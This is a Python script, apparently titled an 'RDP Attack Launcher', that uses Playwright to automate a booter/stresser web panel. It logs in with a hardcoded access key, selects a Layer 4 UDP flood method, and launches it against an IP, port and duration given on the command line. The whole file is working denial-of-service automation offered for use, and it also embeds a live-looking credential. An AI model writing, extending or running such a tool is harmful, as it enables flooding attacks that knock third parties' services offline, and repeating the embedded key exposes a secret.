#!/usr/bin/env python3
"""
RDP Attack Launcher – retrostress.net (real Edge browser)
Usage: python bg.py <IP> <PORT> <DURATION>
Example: python bg.py 20.235.92.205 12544 120
"""

import sys
import time
import random
from playwright.sync_api import sync_playwright

# ========== CONFIGURATION ==========
BASE_URL = "https://retrostress.net"
ACCESS_KEY = "c858971a2d3c44168b58a3e959d0266c2c3698b3906e4dc1af780da3d4550f24"
LAYER = "LAYER 4"
CATEGORY = "UDP"
METHOD = "UDP-BIG"
# ====================================

def random_delay(min_sec=0.5, max_sec=1.5):
    time.sleep(random.uniform(min_sec, max_sec))

def main():
    if len(sys.argv) != 4:
        print("Usage: python bg.py <IP> <PORT> <DURATION>")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = sys.argv[2]
    duration = sys.argv[3]

    print(f"[+] Target: {target_ip}:{target_port} for {duration}s")
    print("[+] Launching Microsoft Edge...")

    with sync_playwright() as p:
        browser = p.chromium.launch(
            channel="msedge",
            headless=False,
            args=["--no-sandbox", "--disable-dev-shm-usage"]
        )
        context = browser.new_context(viewport={"width": 1366, "height": 768})
        page = context.new_page()

        # ---------- LOGIN ----------
        print("[+] Logging in...")
        page.goto(f"{BASE_URL}/auth")
        random_delay(1, 2)
        page.fill("#accessKey", ACCESS_KEY)
        page.click("#loginSubmitBtn")
        page.wait_for_url(f"{BASE_URL}/panel", timeout=15000)
        print("   ✓ Logged in")

        # ---------- SELECT LAYER ----------
        print(f"[+] Selecting layer: {LAYER}")
        page.click(f"button:has-text('{LAYER}')")
        random_delay(0.5, 1)

        # ---------- FILL IP & PORT ----------
        print("[+] Filling target IP and port...")
        page.fill("input[placeholder='127.0.0.1']", target_ip)
        random_delay(0.3, 0.7)
        page.fill("input[type='number']:first-of-type", target_port)
        random_delay(0.3, 0.7)

        # ---------- SELECT CATEGORY ----------
        print(f"[+] Selecting category: {CATEGORY}")
        page.click(f"button:has-text('{CATEGORY}')")
        random_delay(0.5, 1)

        # ---------- SELECT METHOD (UDP-BIG) ----------
        print(f"[+] Selecting method: {METHOD}")
        # Open the method dropdown (the current method display, e.g., "- SYN")
        page.click("text='- SYN'")  # This should open the dropdown
        random_delay(0.5, 1)
        # Wait for the search input inside the dropdown
        search_input = page.wait_for_selector("input[placeholder*='Search methods']", timeout=5000)
        search_input.fill(METHOD)
        random_delay(0.3, 0.7)
        # Wait for the method option to appear and click it
        page.click(f"div:has-text('{METHOD}'), li:has-text('{METHOD}')")
        random_delay(0.5, 1)

        # ---------- SET DURATION ----------
        print("[+] Setting duration...")
        # Find the second number input (duration field)
        duration_inputs = page.query_selector_all("input[type='number']")
        if len(duration_inputs) >= 2:
            duration_inputs[1].fill(duration)
        else:
            # fallback
            page.fill("input[placeholder*='duration']", duration)
        random_delay(0.3, 0.7)

        # ---------- SET CONCURRENTS ----------
        print("[+] Setting concurrents to 1x")
        page.click("button:has-text('1x')")
        random_delay(0.5, 1)

        # ---------- WAIT FOR EXECUTE BUTTON TO BE ENABLED ----------
        print("[+] Waiting for EXECUTE_TEST button to become enabled...")
        execute_btn = page.locator("button:has-text('EXECUTE_TEST')").first
        # Wait up to 15 seconds for the button to be enabled (no disabled attribute)
        for _ in range(30):
            if execute_btn.is_visible():
                disabled = execute_btn.get_attribute("disabled")
                if not disabled:
                    print("   ✓ Execute button is now enabled")
                    break
            time.sleep(0.5)
        else:
            print("   ⚠ Timeout, but will try to click anyway")

        # ---------- START ATTACK ----------
        print("[+] Launching attack...")
        execute_btn.click()
        print("   ✓ Attack started!")

        print(f"\n✅ Attack sent to {target_ip}:{target_port} for {duration}s")
        print("   Browser will close in 10 seconds...")
        time.sleep(10)
        browser.close()

if __name__ == "__main__":
    main()